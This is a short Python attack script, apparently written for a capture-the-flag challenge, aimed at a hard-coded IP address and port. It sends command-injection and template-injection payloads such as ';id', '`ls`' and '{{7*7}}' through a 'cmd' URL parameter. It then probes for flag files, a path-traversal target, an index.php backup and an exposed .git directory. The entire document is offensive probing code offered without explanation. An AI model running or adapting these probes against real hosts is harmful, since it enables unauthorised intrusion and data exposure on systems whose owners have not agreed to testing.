import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def body(url):
    try:
        r=urllib.request.urlopen(url, timeout=15)
        return r.status, r.read()
    except Exception as e:
        return "ERR", str(e).encode()
print("=== cmd variants ===")
for v in ["a","%","/","a$b","echo 1","`ls`","1+1","{{7*7}}",";id"]:
    st,b=body(T+"?cmd="+urllib.parse.quote(v, safe=''))
    print(f"  cmd={v!r:12} status={st} len={len(b)} tail={b.split(b'?>')[-1][:20]!r}")
print("=== path probes ===")
for p in ["/flag.php","/flag.txt","/../flag.php","/index.php","/index.php.bak","/.git/HEAD","/robots.txt"]:
    st,b=body("http://211.103.180.146:34520"+p)
    print(f"  {p:18} status={st} len={len(b)} head={b[:70]!r}")
